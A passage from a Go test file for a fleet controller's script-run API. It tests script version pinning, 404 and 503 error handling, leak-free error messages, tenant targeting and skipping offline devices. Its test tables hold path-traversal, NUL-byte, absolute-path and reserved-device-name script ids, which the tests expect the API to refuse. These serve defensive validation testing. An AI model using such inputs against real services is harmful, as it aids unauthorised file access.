	}

	for secs, want := range map[int]time.Duration{1: time.Second, 170: 170 * time.Second, 3600: time.Hour} {
		rec, queue := post(t, secs)
		require.Equal(t, http.StatusOK, rec.Code, "timeout_seconds=%d body: %s", secs, rec.Body.String())
		queued := queue.PeekForDevice("steward-1")
		require.Len(t, queued, 1)
		assert.Equal(t, want, queued[0].Timeout)
	}

	rec, queue := post(t, nil)
	require.Equal(t, http.StatusOK, rec.Code, "body: %s", rec.Body.String())
	queued := queue.PeekForDevice("steward-1")
	require.Len(t, queued, 1)
	assert.Equal(t, 5*time.Minute, queued[0].Timeout, "absent timeout gets the 5m default")
}

// ---- pinned library script runs ---------------------------------------------

const pinTenant = "test-tenant"

func pinStewards() []fleet.StewardResult {
	return []fleet.StewardResult{{ID: "steward-pin", TenantID: pinTenant}}
}

func assertQueueEmpty(t *testing.T, queue *scriptmodule.ExecutionQueue, deviceID string) {
	t.Helper()
	assert.Empty(t, queue.PeekForDevice(deviceID), "a refused run must queue nothing")
}

func TestPostRunScript_UnresolvableScriptCreatesNothing(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")

	for name, body := range map[string]map[string]interface{}{
		"unknown script":  {"target": "id:steward-pin", "script_id": "nope", "script_version": "1.0.0"},
		"unknown version": {"target": "id:steward-pin", "script_id": "deploy", "script_version": "9.9.9"},
	} {
		t.Run(name, func(t *testing.T) {
			rec := readRunScriptAs(t, server, body)
			assert.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
			assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

func TestPostRunScript_NoLibraryWired_ServiceUnavailable(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	server.SetScriptRepository(nil)

	rec := readRunScriptAs(t, server, map[string]interface{}{"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0"})
	assert.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
	assert.Equal(t, "SERVICE_UNAVAILABLE", codeOf(t, rec))
	assertNoRunCreated(t, manager)
	assertQueueEmpty(t, queue, "steward-pin")
}

// TestPostRunScript_LibraryReadFails_ServiceUnavailable: a store that cannot be read
// is not a missing script. The route answers 503 without the store's error text and
// creates nothing.
func TestPostRunScript_LibraryReadFails_ServiceUnavailable(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	library, err := scriptmodule.NewTenantScriptRepository(namespaceFailStore{
		ConfigStore: pkgtesting.SetupTestStorage(t).GetConfigStore(),
		namespace:   "scripts",
	})
	require.NoError(t, err)
	server.SetScriptRepository(library)

	_, err = library.GetForTenant(pinTenant, "deploy", "")
	require.ErrorContains(t, err, "backend unavailable")
	assert.NotErrorIs(t, err, scriptmodule.ErrScriptNotFound)
	assert.NotErrorIs(t, err, cfgconfig.ErrConfigNotFound)

	for name, body := range map[string]map[string]interface{}{
		"named version": {"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0"},
	} {
		t.Run(name, func(t *testing.T) {
			rec := readRunScriptAs(t, server, body)
			require.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
			var resp ErrorResponse
			require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
			require.NotNil(t, resp.Error)
			assert.Equal(t, "SERVICE_UNAVAILABLE", resp.Error.Code)
			assert.Equal(t, "Script library not available", resp.Error.Message)
			for _, leaked := range []string{"backend unavailable", "failed to read script", pinTenant} {
				assert.NotContains(t, rec.Body.String(), leaked)
			}
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

// TestPostRunScript_IDStoreCannotNameIsNotFoundWithoutRead: a script id that holds a
// character a Windows file name cannot hold, or that is a reserved device name, cannot
// name a stored script in any config store, on any OS. Over a library whose every
// read fails, the route answers 404 SCRIPT_NOT_FOUND, so the store was never asked,
// and creates nothing.
func TestPostRunScript_IDStoreCannotNameIsNotFoundWithoutRead(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	library, err := scriptmodule.NewTenantScriptRepository(namespaceFailStore{
		ConfigStore: pkgtesting.SetupTestStorage(t).GetConfigStore(),
		namespace:   "scripts",
	})
	require.NoError(t, err)
	server.SetScriptRepository(library)

	for name, body := range map[string]map[string]interface{}{
		"id with ?":        {"target": "id:steward-pin", "script_id": "a?b", "script_version": "1.0.0"},
		"id device name":   {"target": "id:steward-pin", "script_id": "CON", "script_version": "1.0.0"},
		"id device ext":    {"target": "id:steward-pin", "script_id": "lpt9.log", "script_version": "1.0.0"},
		"id with colon":    {"target": "id:steward-pin", "script_id": "deploy:v1", "script_version": "1.0.0"},
		"id with pipe":     {"target": "id:steward-pin", "script_id": "a|b", "script_version": "1.0.0"},
		"id with quote":    {"target": "id:steward-pin", "script_id": `a"b`, "script_version": "1.0.0"},
		"id with brackets": {"target": "id:steward-pin", "script_id": "<a>", "script_version": "1.0.0"},
		"id with star":     {"target": "id:steward-pin", "script_id": "a*", "script_version": "1.0.0"},
	} {
		t.Run(name, func(t *testing.T) {
			rec := readRunScriptAs(t, server, body)
			require.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
			assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

// damageStoredRunScript rewrites one stored library object through the real config
// store behind the library so that it no longer reads back: replace is applied to
// the stored bytes (a content edit that fails the integrity check, or a break that
// fails the parse).
func damageStoredRunScript(t *testing.T, store cfgconfig.ConfigStore, tenantID, id, version string, damage func([]byte) []byte) {
	t.Helper()
	key := &cfgconfig.ConfigKey{TenantID: tenantID, Namespace: "scripts", Name: id, Scope: version}
	entry, err := store.GetConfig(context.Background(), key)
	require.NoError(t, err)
	entry.Data = damage(entry.Data)
	require.NoError(t, store.StoreConfig(context.Background(), entry))
}

// TestPostRunScript_StoredRecordOfAnotherVersionIsNotRun: the library answers the
// named key with a record whose own version is another one (a record filed under the
// wrong key, or a case-insensitive file system folding "1.0.0-RC1" onto
// "1.0.0-rc1"). Its content and hash are intact, so only the version check catches
// it: the route answers 404 SCRIPT_NOT_FOUND and creates nothing, so a run never
// executes a version the operator did not name.
func TestPostRunScript_StoredRecordOfAnotherVersionIsNotRun(t *testing.T) {
	t.Parallel()
	server, manager, queue := setupRunServer(t, pinStewards())
	store := pkgtesting.SetupTestStorage(t).GetConfigStore()
	library, err := scriptmodule.NewTenantScriptRepository(store)
	require.NoError(t, err)
	server.SetScriptRepository(library)

	storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")
	storeRunScript(t, server, pinTenant, "deploy", "1.1.0", "echo two\n")
	newer, err := store.GetConfig(context.Background(), &cfgconfig.ConfigKey{TenantID: pinTenant, Namespace: "scripts", Name: "deploy", Scope: "1.1.0"})
	require.NoError(t, err)
	damageStoredRunScript(t, store, pinTenant, "deploy", "1.0.0", func([]byte) []byte { return newer.Data })

	rec := readRunScriptAs(t, server, map[string]interface{}{
		"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0",
	})
	assert.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
	assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
	assertNoRunCreated(t, manager)
	assertQueueEmpty(t, queue, "steward-pin")
}

// TestPostRunScript_DamagedRecordIs503_MissingIs404: a script or version that does
// not exist, and an id or version that cannot name a stored object, is a 404; a
// stored record that does not parse or fails its integrity check is the library's
// 503 with a generic message that carries no stored content, tenant or error text,
// never a server error. Every refusal creates nothing.
func TestPostRunScript_DamagedRecordIs503_MissingIs404(t *testing.T) {
	t.Parallel()
	server, manager, queue := setupRunServer(t, pinStewards())
	store := pkgtesting.SetupTestStorage(t).GetConfigStore()
	library, err := scriptmodule.NewTenantScriptRepository(store)
	require.NoError(t, err)
	server.SetScriptRepository(library)

	storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo ok\n")
	storeRunScript(t, server, pinTenant, "parse-broken", "1.0.0", "echo SECRET-PARSE-BODY\n")
	storeRunScript(t, server, pinTenant, "hash-broken", "1.0.0", "echo SECRET-HASH-BODY\n")
	// The latest pointer and the version entry are separate stored objects.
	for _, scope := range []string{"latest", "1.0.0"} {
		damageStoredRunScript(t, store, pinTenant, "parse-broken", scope, func([]byte) []byte {
			return []byte("DAMAGED-PARSE-MARKER: [unterminated\n  - {")
		})
		damageStoredRunScript(t, store, pinTenant, "hash-broken", scope, func(b []byte) []byte {
			return bytes.Replace(b, []byte("SECRET-HASH-BODY"), []byte("DAMAGED-HASH-MARKER"), 1)
		})
	}

	missing := map[string]map[string]interface{}{
		"unknown script":  {"script_id": "nope", "script_version": "1.0.0"},
		"unknown version": {"script_id": "deploy", "script_version": "9.9.9"},
	}
	unnameable := map[string]map[string]interface{}{
		"id with slash":     {"script_id": "a/b", "script_version": "1.0.0"},
		"id with backslash": {"script_id": `a\b`, "script_version": "1.0.0"},
		"id dot dot":        {"script_id": "..", "script_version": "1.0.0"},
		"id traversal":      {"script_id": "../deploy", "script_version": "1.0.0"},
		"id leading dot":    {"script_id": ".hidden", "script_version": "1.0.0"},
		"id trailing dot":   {"script_id": "deploy.", "script_version": "1.0.0"},
		"id padded":         {"script_id": " deploy", "script_version": "1.0.0"},
		"id with NUL":       {"script_id": "de\x00ploy", "script_version": "1.0.0"},
		"id absolute":       {"script_id": "/opt/scripts/check", "script_version": "1.0.0"},
		"id with ?":         {"script_id": "a?b", "script_version": "1.0.0"},
		"id device name":    {"script_id": "con.txt", "script_version": "1.0.0"},
	}
	for name, body := range merged(missing, unnameable) {
		t.Run("404 "+name, func(t *testing.T) {
			body["target"] = "id:steward-pin"
			rec := readRunScriptAs(t, server, body)
			assert.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
			assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}

	for name, body := range map[string]map[string]interface{}{
		"stored version fails integrity": {"script_id": "hash-broken", "script_version": "1.0.0"},
		"named version does not parse":   {"script_id": "parse-broken", "script_version": "1.0.0"},
	} {
		t.Run("503 "+name, func(t *testing.T) {
			body["target"] = "id:steward-pin"
			rec := readRunScriptAs(t, server, body)
			require.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
			assert.Equal(t, "SERVICE_UNAVAILABLE", codeOf(t, rec))
			var resp ErrorResponse
			require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
			require.NotNil(t, resp.Error)
			assert.Equal(t, "Script library not available", resp.Error.Message)
			for _, leaked := range []string{"DAMAGED", "SECRET", pinTenant, "integrity", "hash", "parse", "yaml", "scripts/", "unterminated"} {
				assert.NotContains(t, rec.Body.String(), leaked)
			}
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

// stripStoredRunScriptField returns a damage function for damageStoredRunScript that
// removes one field from a stored library record and marshals it again: "metadata"
// drops the whole metadata block, "metadata.version" only its version. Content and
// hash are kept, so the record still parses and passes its integrity check.
func stripStoredRunScriptField(t *testing.T, field string) func([]byte) []byte {
	return func(data []byte) []byte {
		t.Helper()
		var record map[string]interface{}
		require.NoError(t, yaml.Unmarshal(data, &record))
		require.Contains(t, record, "content")
		require.Contains(t, record, "hash")
		switch field {
		case "metadata":
			require.Contains(t, record, "metadata")
			delete(record, "metadata")
		case "metadata.version":
			metadata, ok := record["metadata"].(map[string]interface{})
			require.True(t, ok, "stored record has no metadata map")
			require.Contains(t, metadata, "version")
			delete(metadata, "version")
		default:
			t.Fatalf("unknown field %q", field)
		}
		out, err := yaml.Marshal(record)
		require.NoError(t, err)
		return out
	}
}

// TestPostRunScript_IncompleteRecordIs404: a stored record that parses and passes
// its integrity check but reads back with no metadata, or with metadata that has no
// version, names no version the run could be pinned to: the route answers 404
// SCRIPT_NOT_FOUND, never a server error, and creates no run and queues nothing.
// Both stored objects (the "latest" pointer and the version entry) are stripped.
func TestPostRunScript_IncompleteRecordIs404(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	store := pkgtesting.SetupTestStorage(t).GetConfigStore()
	library, err := scriptmodule.NewTenantScriptRepository(store)
	require.NoError(t, err)
	server.SetScriptRepository(library)

	strips := map[string]string{"no-metadata": "metadata", "no-version": "metadata.version"}
	for id, field := range strips {
		storeRunScript(t, server, pinTenant, id, "1.0.0", "echo incomplete\n")
		for _, scope := range []string{"latest", "1.0.0"} {
			damageStoredRunScript(t, store, pinTenant, id, scope, stripStoredRunScriptField(t, field))
		}
	}

	for id := range strips {
		t.Run("404 "+id+" named version", func(t *testing.T) {
			rec := readRunScriptAs(t, server, map[string]interface{}{
				"target": "id:steward-pin", "script_id": id, "script_version": "1.0.0",
			})
			require.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
			assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
			var resp ErrorResponse
			require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
			require.NotNil(t, resp.Error)
			assert.Equal(t, "Script not found", resp.Error.Message)
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

// merged returns the union of the given case tables.
func merged(tables ...map[string]map[string]interface{}) map[string]map[string]interface{} {
	out := map[string]map[string]interface{}{}
	for _, table := range tables {
		for name, body := range table {
			out[name] = body
		}
	}
	return out
}

// TestScriptRefNamesStoredObject_LengthAndInteriorDots: the pre-check accepts valid
// references (an interior "..", a 64 character id) and refuses what cannot fit one
// file name.
func TestScriptRefNamesStoredObject_LengthAndInteriorDots(t *testing.T) {
	long := func(n int) string { return strings.Repeat("a", n) }
	for name, c := range map[string]struct {
		id, version string
		want        bool
	}{
		"interior dots":               {"a..b", "", true},
		"64 char id":                  {long(64), "1.0.0", true},
		"dot dash underscore upper":   {"My-Script_v1.2", "v1.2.3", true},
		"prerelease and build":        {"deploy", "1.0.0-rc.1+build.5", true},
		"v prefix":                    {"deploy", "v1.2.3", true},
		"300 char id":                 {long(300), "", false},
		"300 char version":            {"deploy", long(300), false},
		"200 id and 60 version":       {long(200), long(60), false},
		"fits one component exactly":  {long(200), long(49), true},
		"one byte over the component": {long(200), long(50), false},
		"drive letter":                {"c:evil", "", false},
	} {
		assert.Equal(t, c.want, scriptRefNamesStoredObject(c.id) && scriptRefNamesStoredObject(c.version) && scriptRefFitsFileName(c.id, c.version), name)
	}
}

// TestScriptRefNamesStoredObject_WindowsFileNameRule: the pre-check refuses and
// accepts exactly the values TestValidateLeafField_WindowsFileNameRule
// (pkg/storage/providers/internal/keysafe) holds for the store's key rule, as an id
// and as a version.
func TestScriptRefNamesStoredObject_WindowsFileNameRule(t *testing.T) {
	for value, refused := range map[string]bool{
		"a:b": true, "a*b": true, "a?b": true, "a<b": true, "a>b": true, "a|b": true, `a"b`: true,
		"CON": true, "con": true, "con.txt": true, "COM1": true, "LPT9.log": true, "aux.tar.gz": true,
		"PRN": true, "nul": true, "Lpt1": true,
		"deploy": false, "CONSOLE": false, "COM10": false, "nul-check": false, "My-Script_v1.2": false,
		"deploy-con": false, "LPT0": false, "1.0.0": false,
	} {
		assert.Equal(t, !refused, scriptRefNamesStoredObject(value), value)
		assert.Equal(t, !refused, scriptRefCanExist(value, "1.0.0"), "id "+value)
		assert.Equal(t, !refused, scriptRefCanExist("deploy", value), "version "+value)
	}
}

// TestPostRunScript_ValidReferencesFoundWhenStored: the pre-check does not hide a
// script the store accepts, and an over-long reference is a 404, not a 500. An id
// holding ".." (which no publish produces) is not resolved through the library chain:
// a 404, not a library failure.
func TestPostRunScript_ValidReferencesFoundWhenStored(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	storeRunScript(t, server, pinTenant, "a..b", "1.0.0", "echo a..b\n")
	dotted := readRunScriptAs(t, server, map[string]interface{}{"script_id": "a..b", "script_version": "1.0.0"})
	require.Equal(t, http.StatusNotFound, dotted.Code, dotted.Body.String())
	ids := []string{"My-Script_v1.2", "UPPER", strings.Repeat("a", 64)}
	for _, id := range ids {
		storeRunScript(t, server, pinTenant, id, "1.0.0", "echo "+id+"\n")
		for _, version := range []string{"1.0.0"} {
			body := map[string]interface{}{"target": "id:steward-pin", "script_id": id, "script_version": version}
			rec := readRunScriptAs(t, server, body)
			require.Equal(t, http.StatusOK, rec.Code, id+" "+version+" "+rec.Body.String())
		}
	}

	for name, body := range map[string]map[string]interface{}{
		"300 char id":       {"script_id": strings.Repeat("a", 300), "script_version": "1.0.0"},
		"300 char version":  {"script_id": "UPPER", "script_version": "1.0.0-" + strings.Repeat("a", 294)},
		"200 id and 60 ver": {"script_id": strings.Repeat("a", 200), "script_version": "1.0.0-" + strings.Repeat("a", 54)},
	} {
		body["target"] = "id:steward-pin"
		before, err := manager.ListRuns(context.Background(), "", 100, 0)
		require.NoError(t, err)
		rec := readRunScriptAs(t, server, body)
		assert.Equal(t, http.StatusNotFound, rec.Code, name+" "+rec.Body.String())
		assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec), name)
		after, err := manager.ListRuns(context.Background(), "", 100, 0)
		require.NoError(t, err)
		assert.Len(t, after, len(before), name)
	}
	_ = queue
}

// setupSubtreeRunServer is a run server over the real fleet.MemoryQuery (which
// applies the search filter, unlike staticRunFleetQuery) with stewards in msp-a,
// its child client-1 and the sibling msp-b of the seeded tenant tree.
func setupSubtreeRunServer(t *testing.T) (*Server, *controllerrun.Manager, *scriptmodule.ExecutionQueue) {
	t.Helper()
	server, manager, queue := setupRunServer(t, nil)
	seedTenantTree(t, server)
	server.fleetQuery = fleet.NewMemoryQuery(fixedStewardProvider{
		{ID: "s-msp-a", TenantID: "msp-a"},
		{ID: "s-client-1", TenantID: "client-1"},
		{ID: "s-msp-b", TenantID: "msp-b"},
	})
	return server, manager, queue
}

// runJobDevices posts a signed command and returns the device IDs of the run's jobs.
func runJobDevices(t *testing.T, server *Server, manager *controllerrun.Manager, caller *Principal, target string, signedTargets []string) []string {
	t.Helper()
	rec := postRunCommand(t, server, caller, signedCommandBody(t, server, caller.ID, target, signedTargets))
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	runID := resp.Data.(map[string]interface{})["run_id"].(string)
	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	devices := make([]string, 0, len(jobs))
	for _, job := range jobs {
		devices = append(devices, job.DeviceID)
	}
	return devices
}

// TestPostRunCommand_ParentTenantTargetsChildTenantSteward: a tenant-scoped caller's
// run targets stewards in its descendant tenants, the same set fleet/resolve and
// operator-payload sign/begin resolve for it, and never a sibling tenant's.
func TestPostRunCommand_ParentTenantTargetsChildTenantSteward(t *testing.T) {
	t.Parallel()
	server, manager, queue := setupSubtreeRunServer(t)
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")

	devices := runJobDevices(t, server, manager, caller, "id:s-client-1", []string{"s-client-1"})
	assert.Equal(t, []string{"s-client-1"}, devices, "an id: target in a child tenant gets exactly one job")
	assert.Len(t, queue.PeekForDevice("s-client-1"), 1, "the child-tenant steward has one queued execution")
	assert.Equal(t, 1, queue.GetTotalQueueDepth(), "nothing else is queued")

	devices = runJobDevices(t, server, manager, caller, "all", []string{"s-msp-a", "s-client-1"})
	assert.ElementsMatch(t, []string{"s-msp-a", "s-client-1"}, devices,
		"target all covers the caller's tenant and its child tenant, not the sibling msp-b")
	assert.Len(t, queue.PeekForDevice("s-msp-a"), 1, "the caller's own steward is queued")
	assert.Empty(t, queue.PeekForDevice("s-msp-b"), "a sibling tenant's steward is never queued")
}

// TestPostRun_NoMatchingSteward_RefusedAndNothingCreated: a command run whose
// selector matches no steward is refused with NO_TARGETS_MATCHED, and no run, job or
// queue entry is created.
func TestPostRun_NoMatchingSteward_RefusedAndNothingCreated(t *testing.T) {
	t.Parallel()
	server, manager, queue := setupSubtreeRunServer(t)
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")

	for name, post := range map[string]func() *httptest.ResponseRecorder{
		"command": func() *httptest.ResponseRecorder {
			return postRunCommand(t, server, caller, signedCommandBody(t, server, caller.ID, "id:does-not-exist", []string{"does-not-exist"}))
		},
	} {
		rec := post()
		require.Equal(t, http.StatusBadRequest, rec.Code, "%s: %s", name, rec.Body.String())
		assert.Equal(t, "NO_TARGETS_MATCHED", codeOf(t, rec), name)
		assertNoRunCreated(t, manager)
		assert.Zero(t, queue.GetTotalQueueDepth(), "%s: nothing is queued", name)
	}
}

// TestGetRunJobs_NoteSaysTheScriptRanWithoutAPIAccess verifies that a job whose
// device reported the result of a command that left out the script's cfg API
// scope reads back with the note saying so, and that no other job does.
func TestGetRunJobs_NoteSaysTheScriptRanWithoutAPIAccess(t *testing.T) {
	t.Parallel()
	stewards := []fleet.StewardResult{
		{ID: "device-locked", TenantID: "test-tenant"}, {ID: "device-open", TenantID: "test-tenant"},
	}
	server, manager, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "check", "1.0.0", "echo check\n")
	apiKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	runID := startStepRun(t, server, "test-tenant", execPrincipal.ID, "check")
	ctx := context.Background()
	jobs, err := manager.ListRunJobs(ctx, runID)
	require.NoError(t, err)
	require.Len(t, jobs, 2)
	for _, job := range jobs {
		// Each device's script reports from the command it was sent; only the
		// locked device's command left out the script's API access.
		reporting := "cmd-" + job.DeviceID
		if job.DeviceID == "device-locked" {
			require.NoError(t, manager.RecordJobAPIAccess(ctx, runID, job.JobID, reporting))
		}
		require.NoError(t, manager.SettleJobAPIAccess(ctx, runID, job.JobID, reporting))
		require.NoError(t, manager.RecordJobResult(ctx, runID, job.JobID, job.ExecutionID, false, "done", "", 0))
	}

	rec := getRunJobs(t, server, apiKey, runID)
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	var resp struct {
		Data []map[string]interface{} `json:"data"`
	}
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.Len(t, resp.Data, 2)
	for _, job := range resp.Data {
		if job["device_id"] == "device-locked" {
			assert.Equal(t, "ran without cfg API access (steward locked)", job["note"])
			assert.Equal(t, true, job["api_access_withheld"])
			assert.Equal(t, "done", job["output"])
			continue
		}
		assert.NotContains(t, job, "note")
		assert.NotContains(t, job, "api_access_withheld")
	}
}

// setupFleetStatusRunServer is a run server over the production fleet query, backed by a
// durable steward store that holds one steward of msp-a per status. No steward ever
// connected to this node and its connection registry is empty, as when every steward is
// connected to another controller node. It returns the steward IDs in the given order.
func setupFleetStatusRunServer(t *testing.T, statuses ...business.StewardStatus) (*Server, *controllerrun.Manager, *scriptmodule.ExecutionQueue, []string) {
	t.Helper()
	server, manager, queue := setupRunServer(t, nil)
	seedTenantTree(t, server)
	server.SetRegistry(registry.NewRegistry())
	st, _ := newTestStewardDurableStore(t)
	svc := service.NewControllerService(logging.NewNoopLogger())
	svc.SetStewardStore(st)
	server.controllerService = svc
	server.SetStewardStore(st)
	server.fleetQuery = fleet.NewMemoryQuery(&controllerServiceAdapter{svc: svc})

	ids := make([]string, len(statuses))
	for i, status := range statuses {
		ids[i] = "s-" + string(status)
		seedSteward(t, st, &business.StewardRecord{ID: ids[i], TenantID: "msp-a", Status: status, LastSeen: time.Now()})
		_, state := server.stewardConnectionState(ids[i])
		require.Equal(t, "disconnected", state, ids[i])
	}
	return server, manager, queue, ids
}

// postSkipOfflineCommand posts a command to every steward of msp-a, signed for
// signedTargets. A nil skip sends no skip_offline.
func postSkipOfflineCommand(t *testing.T, server *Server, signedTargets []string, skip interface{}) *httptest.ResponseRecorder {
	t.Helper()
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")
	body := signedCommandBody(t, server, caller.ID, "all", signedTargets)
	if skip != nil {
		body["skip_offline"] = skip
	}
	return postRunCommand(t, server, caller, body)
}

// startedRun returns the answer's data and the device IDs of the jobs of the run it names.
func startedRun(t *testing.T, manager *controllerrun.Manager, rec *httptest.ResponseRecorder) (data map[string]interface{}, devices []string) {
	t.Helper()
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	data = resp.Data.(map[string]interface{})
	jobs, err := manager.ListRunJobs(context.Background(), data["run_id"].(string))
	require.NoError(t, err)
	for _, job := range jobs {
		devices = append(devices, job.DeviceID)
	}
	return data, devices
}

// TestPostRunCommand_SkipOffline: skip_offline makes a job for the active steward, which
// is not connected to this node, and none for the lost one, which the answer names. The
// queue entry carries the whole signed target list, or the steward could not verify it.
func TestPostRunCommand_SkipOffline(t *testing.T) {
	t.Parallel()
	server, manager, queue, ids := setupFleetStatusRunServer(t, business.StewardStatusActive, business.StewardStatusLost)

	data, devices := startedRun(t, manager, postSkipOfflineCommand(t, server, ids, true))

	assert.Equal(t, []string{"s-active"}, devices)
	assert.Equal(t, []interface{}{"s-lost"}, data["skipped_offline"])
	assert.Equal(t, 1, queue.GetTotalQueueDepth())
	queued := queue.PeekForDevice("s-active")
	require.Len(t, queued, 1)
	assert.Equal(t, ids, queued[0].Metadata["targets"], "the signed target list is forwarded whole")

	run, err := manager.GetRun(context.Background(), data["run_id"].(string))
	require.NoError(t, err)
	assert.Equal(t, 1, run.JobCount, "a skipped steward is not counted, so the run can complete")

	details := dispatchAuditDetails(t, server, "msp-a")
	assert.Equal(t, "2", details["target_count"], "the audit event keeps the signed target list")
	assert.Equal(t, "s-active", details["target_0"])
	assert.Equal(t, "s-lost", details["target_1"])
	assert.Equal(t, "1", details["skipped_offline_count"])
}

// dispatchAuditDetails returns the details of the tenant's one operator_payload.dispatch event.
func dispatchAuditDetails(t *testing.T, server *Server, tenantID string) map[string]interface{} {
	t.Helper()
	require.NoError(t, server.auditManager.Flush(context.Background()))
	entries, err := server.auditManager.QueryEntries(context.Background(), &business.AuditFilter{TenantID: tenantID})
	require.NoError(t, err)
	var found []map[string]interface{}
	for _, e := range entries {
		if e.Action == "operator_payload.dispatch" {
			found = append(found, e.Details)
		}
	}
	require.Len(t, found, 1)
	return found[0]
}

// TestPostRunCommand_WithoutSkipOffline: absent or false, an offline steward gets a job as
// before and the answer has no skipped_offline.
func TestPostRunCommand_WithoutSkipOffline(t *testing.T) {
	t.Parallel()
	for name, skip := range map[string]interface{}{"absent": nil, "false": false} {
		t.Run(name, func(t *testing.T) {
			server, manager, queue, ids := setupFleetStatusRunServer(t, business.StewardStatusActive, business.StewardStatusLost)

			data, devices := startedRun(t, manager, postSkipOfflineCommand(t, server, ids, skip))

			assert.ElementsMatch(t, ids, devices)
			assert.NotContains(t, data, "skipped_offline")
			assert.Equal(t, 2, queue.GetTotalQueueDepth())
			assert.NotContains(t, dispatchAuditDetails(t, server, "msp-a"), "skipped_offline_count")
		})
	}
}

// TestPostRunCommand_SkipOffline_NothingToSkip: with no offline match every steward gets a
// job and the answer has no skipped_offline. A tampered steward is not offline.
func TestPostRunCommand_SkipOffline_NothingToSkip(t *testing.T) {
	t.Parallel()
	server, manager, _, ids := setupFleetStatusRunServer(t, business.StewardStatusActive, business.StewardStatusTampered)

	data, devices := startedRun(t, manager, postSkipOfflineCommand(t, server, ids, true))

	assert.ElementsMatch(t, ids, devices)
	assert.NotContains(t, data, "skipped_offline")
}

// TestPostRunCommand_SkipOffline_AllOffline: when every matched steward is offline the run
// is refused and nothing is created; a selector that matches nothing keeps its own code.
func TestPostRunCommand_SkipOffline_AllOffline(t *testing.T) {
	t.Parallel()
	server, manager, queue, ids := setupFleetStatusRunServer(t, business.StewardStatusLost,
		business.StewardStatusDormant, business.StewardStatusArchived, business.StewardStatusRegistered)

	rec := postSkipOfflineCommand(t, server, ids, true)

	require.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
	assert.Equal(t, "NO_CONNECTED_TARGETS", codeOf(t, rec))
	assert.Contains(t, rec.Body.String(), "every matched steward is offline (4 matched)")
	assertNoRunCreated(t, manager)
	assert.Zero(t, queue.GetTotalQueueDepth())

	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")
	body := signedCommandBody(t, server, caller.ID, "id:does-not-exist", []string{"does-not-exist"})
	body["skip_offline"] = true
	rec = postRunCommand(t, server, caller, body)
	require.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
	assert.Equal(t, "NO_TARGETS_MATCHED", codeOf(t, rec))
}

// TestPostRunCommand_SkipOffline_RetiredStewardIsNotReported: a retired steward is no
// target at all, so it is neither named nor counted as skipped.
func TestPostRunCommand_SkipOffline_RetiredStewardIsNotReported(t *testing.T) {
	t.Parallel()
	server, manager, _, ids := setupFleetStatusRunServer(t, business.StewardStatusActive, business.StewardStatusLost,
		business.StewardStatusDeregistered, business.StewardStatusRevoked)

	data, devices := startedRun(t, manager, postSkipOfflineCommand(t, server, ids[:2], true))

	assert.Equal(t, []string{"s-active"}, devices)
	assert.Equal(t, []interface{}{"s-lost"}, data["skipped_offline"])
}

// TestSkipOfflineRunTargets_EveryStatus states the answer for each lifecycle status.
func TestSkipOfflineRunTargets_EveryStatus(t *testing.T) {
	server := setupTestServer(t)
	for status, offline := range map[business.StewardStatus]bool{
		business.StewardStatusActive:       false,
		business.StewardStatusTampered:     false,
		business.StewardStatusRegistered:   true,
		business.StewardStatusLost:         true,
		business.StewardStatusArchived:     true,
